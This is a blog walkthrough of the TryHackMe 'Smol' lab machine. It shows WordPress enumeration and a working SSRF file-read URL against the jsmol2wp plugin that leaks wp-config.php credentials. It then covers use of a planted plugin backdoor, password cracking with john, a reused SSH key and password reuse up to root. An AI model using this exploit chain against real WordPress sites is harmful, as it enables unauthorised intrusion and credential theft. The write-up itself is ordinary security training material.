---
title: "TryHackMe Smol Walkthrough"
description: "TryHackMe Machine Walkthrough"
date: 2025-09-27 00:00:00 +0530
categories: [Walkthrough]
tags: [TryHackMe,Smol,Walkthrough,Linux]
image :
    path : /assets/img/smol/banner.png
---

- Smol is a Linux Medium level machine on TryHackMe centred on a WordPress install . we abuse an SSRF in the jsmol2wp plugin to read the database config , find a backdoor hidden in the Hello Dolly plugin for code execution , crack WordPress hashes , and then hop through a chain of users ( diego , think , gege , xavi ) before reaching root .

| Name       | Smol      |
| ---------- | --------- |
| Level      | Medium    |
| Technology | Linux     |
| Platform   | Tryhackme |

So let's start .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
---------
- nmap shows SSH and HTTP , and the web root redirects to `www.smol.thm` , so i added that to my hosts file .

```bash
nmap -sC -sV -p- 10.201.98.152 --min-rate=5000 -oN result.txt
```

```
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))  www.smol.thm
```

![](/assets/img/smol/20250907104652.png)

- the site is WordPress , so i ran wpscan . it flagged WordPress 6.7.1 and , importantly , the `jsmol2wp` plugin which is vulnerable to an unauthenticated SSRF ( CVE-2018-20463 ) and XSS . it also enumerated the users think , diego and xavi .

```bash
wpscan --url http://www.smol.thm/ --enumerate --api-token <API_KEY>
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
---------
- the jsmol2wp SSRF lets me use a `php://filter` resource to read local files through the plugin . i pointed it straight at `wp-config.php` .

```
http://www.smol.thm/wp-content/plugins/jsmol2wp/php/jsmol.php?isform=true&call=getRawDataFromDatabase&query=php://filter/resource=../../../../wp-config.php
```

- that leaked the database credentials .

```
define( 'DB_USER', 'wpuser' );
define( 'DB_PASSWORD', 'kbLSF2Vop#lw3rjDZ629*Z%G' );
```

- logging into the WordPress admin , there was a hint to check the source of the "Hello Dolly" plugin , and sure enough `hello.php` had a backdoor planted in it , an obfuscated block that executes requests passed to it . since Hello Dolly is loaded on the dashboard , i could trigger that backdoor from the admin panel to get code execution as `www-data` .

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
---------
- with a shell , i logged into MySQL with the config creds and dumped the `wp_users` table , grabbing every user's phpass hash .

```sql
mysql> select * from wp_users;
```

- i cracked them with john and rockyou , and one password came back that worked for diego .

```bash
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

```
sandiegocalifornia
```

```bash
www-data@ip-10-201-98-152:/tmp$ su diego
Password: sandiegocalifornia
diego@ip-10-201-98-152:~$ cat user.txt
```

- diego belonged to the `internal` group , which let me read think's SSH private key . i copied it , fixed the permissions and logged in as think .

```bash
ssh think@10.201.98.152 -i id_rsa
```

- as think i could `su` to gege without a password . in gege's home was a `wordpress.old.zip` , which was password protected , so i cracked it with john .

```bash
su gege
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt   # PKZIP
```

- extracting the old backup gave me an older `wp-config.php` , and that one held xavi's password .

```
define( 'DB_USER', 'xavi' );
define( 'DB_PASSWORD', 'P@ssw0rdxavi@' );
```

- xavi reuses that password on the box , and xavi can run anything with sudo , so it is game over .

```bash
su xavi      # P@ssw0rdxavi@
sudo su
# cat /root/root.txt
```

- Smol is a great medium box , a proper chain : plugin SSRF for file read , a hidden WordPress backdoor for RCE , hash cracking , an exposed SSH key , a cracked backup zip , and finally password reuse into a full sudo account .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
